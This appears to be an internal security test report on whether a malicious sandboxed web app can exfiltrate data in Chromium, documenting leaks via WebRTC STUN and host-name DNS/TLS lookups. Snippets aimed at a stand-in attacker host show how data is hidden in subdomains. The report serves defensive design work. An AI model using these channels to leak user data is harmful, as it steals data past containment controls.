# Q4 in Chromium: does a malicious app get data out?

Spike result · 5 Dec 2026 · covers question 4 of the [packaging spike](../packaging.md) in Chromium on Linux only; iPhone Safari is still to do

## Answer

**No, not fully.** The CSP and the sandbox stop every request, load, pop-up, top-level navigation, external scheme and download we tried, in both frame setups. But data still gets out in two ways that neither covers:

1. **WebRTC** (expected): a peer connection looks up the attacker's STUN host name and sends UDP to it.
2. **Host names** (not expected): Chromium resolves, and often opens a TLS connection to, a host the app names even when the request itself is blocked. That happens for `dns-prefetch` and `preconnect` links, for frame navigations that `frame-src` then blocks (a nested iframe, `location =`, meta refresh, a form post with `allow-forms`), and when the user taps a link whose navigation the sandbox then blocks. The path, query and body never leave, but the host name does, and a host name can carry data (`<data>.attacker.example`): the attacker reads it from their DNS server or the TLS SNI.

The two setups behave the same; `allow-forms` and `allow-modals` open no new kind of channel (details below). The two mitigations tried, CSP `webrtc 'block'` and `X-DNS-Prefetch-Control: off`, do nothing in Chromium 158.

So, under the plan's pass rule ("every channel is either blocked or written up as a known gap with a mitigation"), question 4 does not pass as the design stands: the Security model's claim that "the CSP stops it sending data out" is false in Chromium for a determined app. See [What it means for the design](#what-it-means-for-the-design).

## What was tested

- **Browser:** Playwright's full Chromium 158.0.8127.36 (`channel: 'chromium'`, new headless mode) on Linux, through Node and `require('playwright')`. No Google Chrome, WebKit or Firefox in this container.
- **Server:** `spikes/packaging/`, serving the plan's headers word for word on `https://*.spike.test:8443` (one port, one certificate from a CA made at start-up). Wrapper on `malicious.spike.test`; app frame on `malicious-app.spike.test` in setup (b) and at `malicious.spike.test/app/` in setup (a).
- **Malicious app:** [`testdata/malicious/malicious.html`](../../../testdata/malicious/malicious.html), 74 channels covering the plan's list, plus one (backup from another window) driven from an attacker page. One channel per page load; each runs on a click in the frame (so it has user activation), and the `-tap` channels show a link that the script clicks as a user would. Everything it sends carries a token `leak-<run>-<channel>` in the host name, path, query or body.
- **Attacker:** `attacker.spike.test` and `*.attacker.spike.test` (HTTPS, plus plain HTTP on 8080) log every request; the TLS listener logs every handshake's SNI; UDP listeners on 3478 (answers STUN) and 8443 (QUIC) log every packet.
- **DNS:** our own resolver logs every query. Chromium is pointed at it by running the script in a private mount namespace whose `/etc/resolv.conf` says `nameserver 127.0.0.1`, so Chromium's own DNS client sends every lookup, including `dns-prefetch`, to it. Chromium's net log (`--log-net-log`) is kept as a second record of every resolution and connection.
- **Runs:** the control (the app at top level with no sandbox and no CSP), (a), (b), (b) with `allow-forms allow-modals`, (a) with `allow-forms allow-modals`, and a separate run of the leaking channels with the two mitigations.
- **Control checks:** before each run, an attacker page outside the sandbox fetches, dns-prefetches, preconnects and opens a WebRTC connection with its own tokens. All five logs (HTTP, DNS, TLS, UDP, net log) saw it in every run. Separately, the control run shows each channel itself reaching the logs when nothing blocks it; a channel counts as blocked only if the control saw it.
- **Browser checks per channel:** the top page's URL, pop-ups, downloads (and their file names), dialogs, Chromium's navigation events (CDP) and console messages.

## How to rerun

As root (the mount namespace and port 53 need it), with Go, Node and Playwright's Chromium installed:

```sh
cd spikes/packaging
node scripts/q4.js                                     # control, (a), (b) and both token variants; about 20 minutes
node scripts/q4.js --runs none,b-hardened \
  --channels fetch,dns-prefetch,preconnect,iframe,nav-self,meta-refresh,form-self,nav-top-tap,link-blank-tap,webrtc
```

Each run writes `results/q4-<time>/results.md` (this table plus the evidence for every cell), `results.json`, the raw logs and one net log per run. See the [spike code README](../../../spikes/packaging/README.md).

## Results

"Blocked" means nothing with the channel's token reached the attacker, DNS, TLS, UDP or net logs, the top page stayed put, no pop-up opened and the app saved no file, while the control saw the channel. "Host name leaks" means DNS (and for most, a TLS handshake) for the token's host, but no request. "Not proven" means the control did not see it either, so a silent log proves nothing.

| Group | Channel | Control | (a) | (b) | (b) + forms, modals | (a) + forms, modals | What blocked it |
| --- | --- | --- | --- | --- | --- | --- | --- |
| Requests | `fetch` (POST body) | seen | blocked | blocked | blocked | blocked | CSP `connect-src` |
| Requests | XHR | seen | blocked | blocked | blocked | blocked | `connect-src` |
| Requests | `sendBeacon` | seen | blocked | blocked | blocked | blocked | `connect-src` |
| Requests | WebSocket | seen | blocked | blocked | blocked | blocked | `connect-src` |
| Requests | EventSource | seen | blocked | blocked | blocked | blocked | `connect-src` |
| Requests | `<a ping>` | seen | blocked | blocked | blocked | blocked | `connect-src` |
| Requests | `fetch` to plain HTTP | not seen | not proven | not proven | not proven | not proven | `connect-src` in the sandboxed runs; the control is stopped by mixed-content blocking, so silence proves nothing |
| Requests | `fetch` to an IP address | seen | blocked | blocked | blocked | blocked | `connect-src` |
| Requests | `fetchLater` | seen | blocked | blocked | blocked | blocked | `connect-src` |
| Requests | WebTransport | seen | blocked | blocked | blocked | blocked | `connect-src` |
| Loads | Image beacon | seen | blocked | blocked | blocked | blocked | `img-src` |
| Loads | CSS `url()` | seen | blocked | blocked | blocked | blocked | `img-src` |
| Loads | `@font-face` | seen | blocked | blocked | blocked | blocked | `font-src` |
| Loads | `@import` | seen | blocked | blocked | blocked | blocked | `style-src-elem` (from `style-src`) |
| Loads | `<link rel=stylesheet>` | seen | blocked | blocked | blocked | blocked | `style-src-elem` (from `style-src`) |
| Loads | `<script src>` | seen | blocked | blocked | blocked | blocked | `script-src` |
| Loads | `import()` | seen | blocked | blocked | blocked | blocked | `script-src` |
| Loads | `<link rel=prefetch>` | seen | blocked | blocked | blocked | blocked | `default-src` |
| Loads | `<link rel=preload>` | seen | blocked | blocked | blocked | blocked | `connect-src` |
| Loads | Speculation rules prefetch | seen | blocked | blocked | blocked | blocked | Not found: no CSP report or console message; cause not checked |
| Loads | `<object>` | seen | blocked | blocked | blocked | blocked | `object-src` |
| Loads | `<embed>` | seen | blocked | blocked | blocked | blocked | `object-src` |
| Loads | Nested `<iframe>` | seen | **host name leaks** | **host name leaks** | **host name leaks** | **host name leaks** | `frame-src 'none'` stops the request, after DNS and TLS |
| Loads | `<video>`, `<audio>` | seen | blocked | blocked | blocked | blocked | `media-src` (from `default-src`) |
| Loads | SVG `<image>` | seen | blocked | blocked | blocked | blocked | `img-src` |
| Loads | `attributionsrc` | not seen | not proven | not proven | not proven | not proven | API inactive in this build |
| Loads | `fetch` from a blob: worker | seen | blocked | blocked | blocked | blocked | Creating the worker is blocked (no `blob:` in `script-src`) |
| Loads | `report-uri` in a `<meta>` CSP | not seen | not proven | not proven | not proven | not proven | Ignored in `<meta>` (as specified), even in the control |
| DNS | `<link rel=dns-prefetch>` | seen | **host name leaks** | **host name leaks** | **host name leaks** | **host name leaks** | Not covered by CSP |
| DNS | `<link rel=preconnect>` | seen | **host name leaks** | **host name leaks** | **host name leaks** | **host name leaks** | Not covered by CSP |
| Navigation | `location =` in the frame | seen | **host name leaks** | **host name leaks** | **host name leaks** | **host name leaks** | Wrapper `frame-src`, after DNS and TLS |
| Navigation | Meta refresh in the frame | seen | **host name leaks** | **host name leaks** | **host name leaks** | **host name leaks** | Wrapper `frame-src`, after DNS and TLS |
| Navigation | `top.location =` | seen | blocked | blocked | blocked | blocked | Sandbox |
| Navigation | `target=_top` link, clicked in script | seen | blocked | blocked | blocked | blocked | Sandbox |
| Navigation | `target=_top` link, tapped | seen | **host name leaks** | **host name leaks** | **host name leaks** | **host name leaks** | Sandbox, after a preconnect on tap |
| Navigation | `window.open` | seen | blocked | blocked | blocked | blocked | Sandbox |
| Navigation | `target=_blank` link, clicked in script | seen | blocked | blocked | blocked | blocked | Sandbox |
| Navigation | `target=_blank` link, tapped | seen | **host name leaks** | **host name leaks** | **host name leaks** | **host name leaks** | Sandbox, after a preconnect on tap |
| Navigation | Form post, same frame | seen | blocked | blocked | **host name leaks** | **host name leaks** | Sandbox without `allow-forms`; with it, `form-action 'none'` and `frame-src`, after DNS and TLS |
| Navigation | Form post, `target=_blank` | seen | blocked | blocked | blocked | blocked | Sandbox |
| Navigation | Form post, `target=_top` | seen | blocked | blocked | blocked | blocked | Sandbox |
| Schemes | `mailto:`, `sms:`, `tel:`, `snugleak:` × 5 ways (20 channels) | seen | blocked | blocked | blocked | blocked | In the frame: wrapper `frame-src`. Top page: sandbox |
| Other | WebRTC (`RTCPeerConnection`, STUN) | seen | **LEAKS** | **LEAKS** | **LEAKS** | **LEAKS** | Nothing |
| Other | Download (blob: and data: links) | seen | blocked | blocked | blocked | blocked | Sandbox (no `allow-downloads`) |
| Other | `postMessage` to parent and top | n/a | ignored | ignored | ignored | ignored | Wrapper: "not a backup message" |
| Other | Remove own sandbox | n/a | blocked | blocked | blocked | blocked | `frameElement` is null; `parent.document` throws |
| Other | `document.domain = 'spike.test'` | n/a | blocked | blocked | blocked | blocked | Setter throws |
| Backup | Well-formed backup after a tap | n/a | saved | saved | saved | saved | (Control for the bridge: one file, the wrapper's name) |
| Backup | Not JSON | n/a | blocked | blocked | blocked | blocked | Wrapper: "not JSON" |
| Backup | Over 1 MiB | n/a | blocked | blocked | blocked | blocked | Wrapper: "over the size limit" |
| Backup | Own file name and type | n/a | blocked | blocked | blocked | blocked | Saved, but as `malicious-backup-<date>.json` |
| Backup | 20 saves from one tap | n/a | blocked | blocked | blocked | blocked | 1 saved, 19 "already saved for this activation" |
| Backup | Sent 6 s after the tap | n/a | blocked | blocked | blocked | blocked | Wrapper: "no user activation" |
| Backup | Sent from another window | n/a | blocked | blocked | blocked | blocked | Wrapper: "source is not the app frame"; framing the wrapper blocked by `frame-ancestors 'none'` |

The five ways for each scheme: `location =` in the frame, a link clicked in script, a tapped link, `top.location =`, and a tapped `target=_top` link. In the control, `mailto:` launched the system handler ("Launched external handler for 'mailto:leak-…'"); `sms:`, `tel:` and the custom scheme started a navigation to the scheme but had no handler installed in the container.

## The leaks and their evidence

All entries below are from the run of 5 Dec 2026 (`results/q4-2026-12-05T12-05-11-080Z`); setup (b) is quoted, and (a) and the token variants show the same events with their own tokens.

**WebRTC.** `new RTCPeerConnection({ iceServers: [{ urls: 'stun:<token>.attacker.spike.test:3478' }, …] })` and `createOffer`. Resolver: `leak-b-webrtc.attacker.spike.test` type A. UDP log: a 20-byte STUN binding request to port 3478; our server answered and the app got a server-reflexive candidate. Nothing in the console about CSP: neither CSP nor the sandbox covers it, and `webrtc 'block'` is reported as "Unrecognized Content-Security-Policy directive 'webrtc'". Not tried: a TURN server with the data as the user name, or a data channel to a peer whose details are built into the app, both of which would carry arbitrary data once UDP gets out.

**`dns-prefetch`.** `<link rel=dns-prefetch href="//<token>.attacker.spike.test">`. Resolver: `leak-b-dns-prefetch.attacker.spike.test` types A and HTTPS. No connection. Still leaks with `X-DNS-Prefetch-Control: off` on the app document.

**`preconnect`.** `<link rel=preconnect href="https://<token>.attacker.spike.test:8443">`. Resolver: the name (A and HTTPS); TLS log: a handshake with SNI `leak-b-preconnect.attacker.spike.test`; no HTTP request.

**Blocked frame navigations.** For a nested `<iframe src>`, `location =`, a meta refresh and (with `allow-forms`) a same-frame form post, the console shows the block ("Framing 'https://leak-b-nav-self.attacker.spike.test:8443/' violates … frame-src https://malicious-app.spike.test:8443"; for the form, also a `form-action` CSP report). But the net log shows a browser preconnect first (`HTTP_STREAM_JOB_CONTROLLER is_preconnect: true` for the full URL), the resolver logs the name and the TLS log has a handshake with the token as SNI. No HTTP request arrives.

**Tapped links.** For a tapped `target=_top` or `target=_blank` link to the attacker, the console shows the sandbox block ("Unsafe attempt to initiate navigation…", "Blocked opening … in a new window because the request was made in a sandboxed frame"), but the net log shows a speculative lookup (`is_speculative: true`) and a preconnect to the link's origin, matching Chromium's preconnect on pointer-down. The same links clicked in script cause no lookup.

**What the host-name leaks carry.** Only the host name: up to 253 characters, any number of names per page (one element each), so in practice any amount of data. On a real device the lookup goes to the device's resolver, which forwards it to the attacker's authoritative DNS server; the TLS handshake only reaches the attacker if the name resolves to them. Through Tailscale, MagicDNS forwards names outside the tailnet to the normal upstream resolvers, so the tailnet does not stop this.

## Token variants

- **`allow-modals`:** no channel changed. No dialog appeared in any channel (the app opens none).
- **`allow-forms`:** form posts to the same frame now get past the sandbox and are stopped by `form-action 'none'` and `frame-src`, after DNS and TLS. That is the same host-name leak `location =`, a meta refresh and a nested iframe already give without the token, so `allow-forms` adds a route, not a new kind of channel. `target=_blank` and `target=_top` posts stay blocked by the sandbox.
- **(a) versus (b):** identical results for every channel.

So, on Chromium evidence, the plan's rule "allow the token if the malicious tests show it opens no way out" lets both tokens through. iPhone Safari still has to confirm.

## What it means for the design

The plan's failure table, row "A channel cannot be blocked": the threat row "A static app sends what you type to an outside server" and the Security model's "the CSP stops it sending data out" change. What the CSP and sandbox do achieve, in Chromium: no request, body, pop-up, top-level navigation, external app launch or file reaches the outside. What they do not: data hidden in host names (DNS, and TLS SNI), and WebRTC.

Mitigations to weigh (none tested beyond the two that failed):

- **Upload check.** Flag `RTCPeerConnection`, `dns-prefetch` and `preconnect` links, and any outside URL in the file (the sample apps have none except the one Chart.js URL, which is rewritten at upload). This catches apps that do it openly; it cannot catch a deliberately hidden one, because the host name can be built at run time.
- **Reword the promise.** "Apps cannot send your data out" becomes something like "apps cannot load or send anything from the internet; a deliberately malicious app could still leak small amounts through DNS or WebRTC". The tailnet-only reach and per-app origins are unaffected.
- **Browser level.** No web-exposed control was found: Chromium 158 ignores CSP `webrtc` and still prefetches with `X-DNS-Prefetch-Control: off`. Chrome enterprise policies or settings (for example turning off page preloading) could reduce the preconnects on a managed device, but that is not something the store controls on a user's phone.
- **Network level.** A DNS filter on the device that only resolves the tailnet and known names would stop the DNS part, but it would apply to all browsing, not just the apps. Not a v1 option.

The design decision is the user's to make; this spike only shows the gap is real in Chromium.

## Known gaps

- **iPhone Safari and WebKit:** not tested; no WebKit here (Playwright's WebKit is not installed and must not be added for this task). The iPhone run needs a real resolver on the LAN: the server has it (`-dns-addr :53 -dns-answer <LAN IP>`; it refuses names outside `spike.test`, so the phone has no other internet while it uses it), plus the CA at `spikes/packaging/.state/ca.pem` installed as a profile.
- **Desktop Chrome:** tested Chromium in new headless mode, not branded Chrome with a window. Chrome's own preloading settings and field trials may differ. The container's Chromium is enterprise-managed (policies in `/etc/chromium/policies/managed/`), which turns off its DNS-over-HTTPS settings; that is why the mount-namespace resolver was used instead.
- **Playwright defaults:** Playwright normally turns Chrome's pop-up blocker off; the script turns it back on. Playwright's default contexts are incognito-like and there Chromium does no `dns-prefetch` or `preconnect`, so a fresh persistent profile is used per run.
- **Not proven:** plain-HTTP `fetch` (blocked by mixed-content rules before CSP, so the control never sends it either), `attributionsrc` (inactive here) and a `<meta>` CSP's `report-uri` (ignored as specified).
- **UDP attribution:** UDP packets carry no token, so they are matched to the channel by time window. In the sandboxed runs UDP appeared only during the WebRTC channel, which also had its token in DNS. In the control, QUIC packets from the WebTransport channel spilled into the next channel's window.
- **Not tried:** full WebRTC data or TURN credentials as a channel; permission prompts (notifications, geolocation), clipboard, Web Share, Push and Background Sync; an app registering its own service worker in (b), or using the injected one; timing or cache side channels; reading another app's storage (that is question 2's storage check).
- **Backup rules:** checked as message handling and downloads in Chromium only. "One save per activation" is approximated as one save per 5-second window while `navigator.userActivation.isActive`, because the wrapper cannot see when the tap happened. Whether the save works without user activation in the top page, and on an iPhone home-screen app, is for the backup part of the spike.
- **Other observations:** in setup (a), Chromium logs "The page requested an origin-keyed agent cluster using the Origin-Agent-Cluster header, but could not be origin-keyed since the origin … had previously been placed in a site-keyed agent cluster" for the app document; not investigated, and it changed no Q4 result. Service workers register on both origins only because the leaf certificate is trusted by its SPKI hash (`--ignore-certificate-errors-spki-list`); with Playwright's `ignoreHTTPSErrors` they fail with "An SSL certificate error occurred when fetching the script".
